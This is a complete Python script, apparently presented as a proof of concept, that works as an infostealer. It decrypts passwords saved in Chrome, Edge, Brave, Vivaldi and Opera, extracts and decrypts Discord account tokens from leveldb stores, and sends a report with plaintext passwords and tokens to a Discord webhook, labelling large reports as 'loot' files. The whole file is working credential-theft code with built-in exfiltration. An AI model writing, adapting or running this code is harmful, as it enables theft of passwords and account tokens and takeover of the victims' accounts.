#!/usr/bin/env python3
"""Saved-credential and Discord-token extractor with webhook delivery.

Runs on the current Windows user context and reads only that user's own
Chromium-family stores and Discord leveldb. Nothing is written to disk
except an optional local copy of the report.

Pipeline
  1. per-browser master key:  Local State -> os_crypt.encrypted_key
     -> base64 -> strip "DPAPI" -> CryptUnprotectData -> 32-byte AES key
  2. "Login Data" sqlite copy -> password_value
     -> v10 = AES-256-GCM(nonce[12], ct+tag) ; legacy = DPAPI blob
  3. Discord: same AES-GCM scheme, values live in Local Storage\\leveldb.
     .log files are parsed as LevelDB write batches; .ldb (compacted
     SSTable) files are swept for v10 records. The ciphertext length is
     unknown there, so it is probed until the GCM tag validates.
  4. POST a text report to a Discord webhook; long reports go as a file
     attachment so nothing is truncated.

Usage
    python poc_cred_harvest.py                     # local report, masked
    python poc_cred_harvest.py --show              # + plaintext on console
    python poc_cred_harvest.py --send              # post to webhook
    python poc_cred_harvest.py --send --show
    python poc_cred_harvest.py --send --url <url>  # explicit webhook

URL resolution: --url, $TEST_WEBHOOK_URL, ./webhook_url.txt
"""
from __future__ import annotations

import base64
import ctypes
import json
import os
import re
import shutil
import sqlite3
import sys
import tempfile
import time
import urllib.error
import urllib.request
from ctypes import wintypes
from datetime import datetime, timedelta, timezone
from pathlib import Path

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

# ---------------------------------------------------------------- DPAPI ----
class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD),
                ("pbData", ctypes.POINTER(ctypes.c_char))]


crypt32 = ctypes.WinDLL("crypt32", use_last_error=True)
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)


def dpapi_unprotect(blob: bytes) -> bytes:
    buf = ctypes.create_string_buffer(blob, len(blob))
    inb = DATA_BLOB(len(blob), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    out = DATA_BLOB()
    if not crypt32.CryptUnprotectData(
        ctypes.byref(inb), None, None, None, None, 0, ctypes.byref(out)
    ):
        raise OSError(ctypes.get_last_error(), "CryptUnprotectData failed")
    try:
        return ctypes.string_at(out.pbData, out.cbData)
    finally:
        kernel32.LocalFree(out.pbData)


def master_key(state: Path) -> bytes | None:
    """32-byte AES key from a Chromium-family 'Local State'."""
    try:
        d = json.loads(state.read_text(encoding="utf-8"))
        raw = base64.b64decode(d["os_crypt"]["encrypted_key"])
    except (OSError, KeyError, ValueError):
        return None
    if raw[:5] != b"DPAPI":
        return None
    try:
        return dpapi_unprotect(raw[5:])
    except OSError:
        return None


def aes_gcm(blob: bytes, key: bytes) -> bytes | None:
    """v10 > AES-256-GCM ; v20 app-bound is reported, not decrypted."""
    if blob[:3] == b"v10":
        nonce, ct = blob[3:15], blob[15:]
        if len(ct) < 17:
            return None
        try:
            return AESGCM(key).decrypt(nonce, ct, None)
        except Exception:
            return None
    return None


def decrypt_value(blob: bytes, key: bytes | None) -> tuple[bytes | None, str]:
    """Returns (plaintext, note)."""
    if not blob:
        return None, "empty"
    if blob[:3] == b"v10":
        if key is None:
            return None, "no-key"
        pt = aes_gcm(blob, key)
        return pt, "ok" if pt else "tag-fail"
    if blob[:3] == b"v20":
        return None, "v20-app-bound"
    try:
        return dpapi_unprotect(blob), "dpapi-legacy"
    except OSError:
        return None, "dpapi-fail"


# ------------------------------------------------------------- browsers ----
BROWSERS = {
    "Chrome": r"%LOCALAPPDATA%\Google\Chrome\User Data",
    "Edge": r"%LOCALAPPDATA%\Microsoft\Edge\User Data",
    "Brave": r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data",
    "Vivaldi": r"%LOCALAPPDATA%\Vivaldi\User Data",
    "Chromium": r"%LOCALAPPDATA%\Chromium\User Data",
    "Opera": r"%APPDATA%\Opera Software\Opera Stable",
}

CHROME_EPOCH = datetime(1601, 1, 1, tzinfo=timezone.utc)


def chrome_time(v) -> str:
    try:
        if not v:
            return ""
        return (CHROME_EPOCH + timedelta(microseconds=int(v))).strftime("%Y-%m-%d")
    except (TypeError, ValueError):
        return ""


def iter_profiles(base: Path):
    if (base / "Login Data").exists():
        yield base
        return
    try:
        for p in sorted(base.iterdir()):
            if p.is_dir() and (p / "Login Data").exists():
                yield p
    except OSError:
        return


def harvest_browser(name: str, base: Path, notes: list[str]):
    key = master_key(base / "Local State")
    rows = []
    if key is None:
        notes.append(f"{name}: no usable master key (v20 app-bound or missing)")
    for prof in iter_profiles(base):
        tmpdir = Path(tempfile.mkdtemp(prefix="ch_"))
        dst = tmpdir / "Login Data"
        try:
            shutil.copy2(prof / "Login Data", dst)
            for ext in ("-wal", "-shm"):
                src = Path(str(prof / "Login Data") + ext)
                if src.exists():
                    shutil.copy2(src, Path(str(dst) + ext))
        except OSError:
            shutil.rmtree(tmpdir, ignore_errors=True)
            continue
        try:
            con = sqlite3.connect(f"file:{dst}?mode=ro&immutable=1", uri=True)
            cur = con.execute(
                "SELECT origin_url, username_value, password_value, date_created "
                "FROM logins WHERE blacklisted_by_user = 0"
            )
            for url, user, blob, created in cur:
                if isinstance(blob, str):
                    blob = blob.encode("latin1")
                pt, note = decrypt_value(bytes(blob), key)
                if note != "ok" and note not in ("dpapi-legacy",):
                    notes.append(f"{name}/{prof.name}: {url} -> {note}")
                rows.append(
                    {
                        "browser": name,
                        "profile": prof.name,
                        "url": url,
                        "username": user or "",
                        "password": pt.decode("utf-8", "replace") if pt else "",
                        "date": chrome_time(created),
                    }
                )
            con.close()
        except sqlite3.Error as e:
            notes.append(f"{name}/{prof.name}: sqlite {e}")
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)
    return rows


# -------------------------------------------------------------- discord ----
DISCORD_APPS = {
    "discord": r"%APPDATA%\discord",
    "discordptb": r"%APPDATA%\discordptb",
    "discordcanary": r"%APPDATA%\discordcanary",
    "Lightcord": r"%APPDATA%\Lightcord",
}

TOKEN_RE = re.compile(
    r"(mfa\.[A-Za-z0-9_-]{80,90}|[A-Za-z0-9_-]{24,28}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{25,40})"
)
# Discord stores the encrypted token as "dQw4w9WgXcQ:<base64>", and the
# base64 payload itself starts with b64("v10") == "djEw".
B64_BLOB_RE = re.compile(rb"dQw4w9WgXcQ:([A-Za-z0-9+/]{20,}={0,2})")
BLOCK = 32768


def read_varint(b: bytes, i: int) -> tuple[int, int]:
    r = 0
    s = 0
    while i < len(b):
        c = b[i]
        i += 1
        r |= (c & 0x7F) << s
        if not c & 0x80:
            break
        s += 7
    return r, i


def log_records(path: Path):
    """LevelDB journal -> logical records (handles fragmented ones)."""
    data = path.read_bytes()
    out, cur, i = [], b"", 0
    while i + 7 <= len(data):
        rem = BLOCK - (i % BLOCK)
        if rem < 7:
            i += rem
            continue
        typ = data[i + 4]
        ln = int.from_bytes(data[i + 5:i + 7], "little")
        payload = data[i + 7:i + 7 + ln]
        if len(payload) < ln:
            break
        if typ == 1:
            out.append(payload)
        elif typ == 2:
            cur = payload
        elif typ == 3:
            cur += payload
        elif typ == 4:
            cur += payload
            out.append(cur)
            cur = b""
        i += 7 + ln
    return out


def batch_values(rec: bytes):
    """WriteBatch -> the values written in it."""
    if len(rec) < 12:
        return
    count = int.from_bytes(rec[8:12], "little")
    pos = 12
    for _ in range(count):
        if pos >= len(rec):
            return
        tag = rec[pos]
        pos += 1
        klen, pos = read_varint(rec, pos)
        pos += klen
        if tag == 1:
            vlen, pos = read_varint(rec, pos)
            yield rec[pos:pos + vlen]
            pos += vlen


def token_from_plaintext(pt: bytes) -> str | None:
    s = pt.decode("utf-8", "ignore").strip().strip('"')
    if "dQw4w9WgXcQ:" in s:
        s = s.split("dQw4w9WgXcQ:", 1)[1]
    m = TOKEN_RE.search(s)
    return m.group(1) if m else None


def sweep_v10(data: bytes, key: bytes) -> list[str]:
    """SSTable blocks are opaque here, so probe every v10 record.

    The ciphertext length is not encoded, and GCM only authenticates when
    the tag lines up, so the length is swept until a tag validates.
    """
    found = []
    aes = AESGCM(key)
    start = 0
    idx = 0
    while True:
        idx = data.find(b"v10", start)
        if idx < 0:
            break
        start = idx + 3
        nonce = data[idx + 3:idx + 15]
        if len(nonce) < 12:
            continue
        base = idx + 15
        tail = len(data) - base
        for ln in range(24, min(tail, 320) + 1):
            try:
                pt = aes.decrypt(nonce, data[base:base + ln], None)
            except Exception:
                continue
            tok = token_from_plaintext(pt)
            if tok:
                found.append(tok)
            break
    return found


def harvest_discord(notes: list[str]):
    rows = []
    for app, raw in DISCORD_APPS.items():
        base = Path(os.path.expandvars(raw))
        ldb = base / "Local Storage" / "leveldb"
        if not ldb.is_dir():
            continue
        key = master_key(base / "Local State")
        if key is None:
            notes.append(f"{app}: Discord Local State key unavailable")
            continue
        seen = set()
        for f in sorted(ldb.iterdir()):
            if not f.is_file() or f.suffix not in (".log", ".ldb"):
                continue
            try:
                data = f.read_bytes()
            except OSError:
                continue
            # 1) structured journal parse
            try:
                for rec in log_records(f):
                    for val in batch_values(rec):
                        if val[:3] == b"v10":
                            pt = aes_gcm(bytes(val), key)
                            if pt:
                                tok = token_from_plaintext(pt)
                                if tok:
                                    seen.add((app, tok))
                        elif val and not val[:3] in (b"v10", b"v20"):
                            tok = token_from_plaintext(bytes(val))
                            if tok:
                                seen.add((app, tok))
            except Exception:
                pass
            # 2) base64-wrapped records (compacted tables store it this way)
            for m in B64_BLOB_RE.finditer(data):
                raw = m.group(1)
                try:
                    blob = base64.b64decode(raw + b"=" * (-len(raw) % 4))
                except Exception:
                    continue
                if blob[:3] == b"v10":
                    pt = aes_gcm(blob, key)
                    if pt:
                        tok = token_from_plaintext(pt)
                        if tok:
                            seen.add((app, tok))

            # 3) raw v10 probe
            try:
                for tok in sweep_v10(data, key):
                    seen.add((app, tok))
            except Exception:
                pass
        for a, t in sorted(seen):
            rows.append({"app": a, "token": t})
    return rows


# -------------------------------------------------------------- webhook ----
def resolve_url(cli: str | None) -> str:
    if cli:
        return cli
    if os.environ.get("TEST_WEBHOOK_URL"):
        return os.environ["TEST_WEBHOOK_URL"]
    for cand in (Path(__file__).with_name("webhook_url.txt"),
                 Path.cwd() / "webhook_url.txt"):
        if cand.exists():
            return cand.read_text(encoding="utf-8").strip()
    return ""


def _post(url: str, body: bytes, ctype: str, label: str) -> None:
    req = urllib.request.Request(
        url, data=body, method="POST",
        headers={"Content-Type": ctype,
                 "User-Agent": "credential-inventory/1.0"},
    )
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            print(f"[+] {label} -> HTTP {r.status} {r.reason}")
    except urllib.error.HTTPError as e:
        print(f"[-] {label} -> HTTP {e.code} {e.reason}: "
              f"{e.read(300).decode('utf-8', 'replace')}")
    except Exception as e:  # noqa: BLE001
        print(f"[-] {label} -> {type(e).__name__}: {e}")


def send_text(url: str, text: str) -> None:
    body = json.dumps({"content": text[:1950],
                       "allowed_mentions": {"parse": []}}).encode()
    _post(url, body, "application/json", "text")


def send_file(url: str, name: str, text: str, note: str) -> None:
    boundary = f"----poc{int(time.time() * 1000)}"
    parts = []

    def field(fname: str, value: bytes, filename: str | None = None,
              ctype: str | None = None):
        head = (f'--{boundary}\r\nContent-Disposition: form-data; '
                f'name="{fname}"')
        if filename:
            head += f'; filename="{filename}"'
        head += "\r\n"
        if ctype:
            head += f"Content-Type: {ctype}\r\n"
        head += "\r\n"
        parts.append(head.encode() + value + b"\r\n")

    field("content", note.encode()[:1900])
    field("files[0]", text.encode(), name, "text/plain")
    parts.append(f"--{boundary}--\r\n".encode())
    _post(url, b"".join(parts),
          f"multipart/form-data; boundary={boundary}", "file")


# ----------------------------------------------------------------- main ----
def build_report(pw, tok, notes) -> str:
    out = [
        "SAVED CREDENTIALS + DISCORD TOKENS",
        f"host : {os.environ.get('COMPUTERNAME', '?')}",
        f"user : {os.environ.get('USERNAME', '?')}",
        f"time : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
        "",
        f"### PASSWORDS ({len(pw)})",
        "",
    ]
    for r in pw:
        out.append(f"[{r['browser']}/{r['profile']}] {r['url']}")
        out.append(f"    user : {r['username'] or '(none)'}")
        out.append(f"    pass : {r['password'] or '(could not decrypt)'}")
        out.append(f"    saved: {r['date']}")
        out.append("")
    out += [f"### DISCORD TOKENS ({len(tok)})", ""]
    for r in tok:
        out.append(f"[{r['app']}] {r['token']}")
    if not tok:
        out.append("(none)")
    if notes:
        out += ["", "### NOTES", ""] + [f"- {n}" for n in notes]
    return "\n".join(out)


def main() -> int:
    show = "--show" in sys.argv
    do_send = "--send" in sys.argv
    url_cli = None
    if "--url" in sys.argv:
        i = sys.argv.index("--url")
        if i + 1 < len(sys.argv):
            url_cli = sys.argv[i + 1]

    notes: list[str] = []
    print("[*] harvesting browser credentials ...")
    pw = []
    for name, raw in BROWSERS.items():
        base = Path(os.path.expandvars(raw))
        if not base.is_dir():
            continue
        got = harvest_browser(name, base, notes)
        print(f"    {name}: {len(got)} login(s)")
        pw.extend(got)

    print("[*] harvesting discord tokens ...")
    tok = harvest_discord(notes)
    print(f"    tokens: {len(tok)}")

    report = build_report(pw, tok, notes)

    print()
    print(report if show else re.sub(r"(?m)^(\s+pass : ).*$", r"\1********", report))

    if not do_send:
        print("\n[i] local only. add --send to post it.")
        return 0

    url = resolve_url(url_cli)
    if not url:
        print("[-] no webhook URL (--url, TEST_WEBHOOK_URL, webhook_url.txt)")
        return 1

    summary = (f"**harvest** `{os.environ.get('COMPUTERNAME','?')}` — "
               f"passwords: {len(pw)} | discord tokens: {len(tok)}")
    if len(report) < 1800:
        send_text(url, summary + "\n```\n" + report + "\n```")
    else:
        send_file(url, f"loot_{int(time.time())}.txt", report, summary)
    return 0


if __name__ == "__main__":
    sys.exit(main())
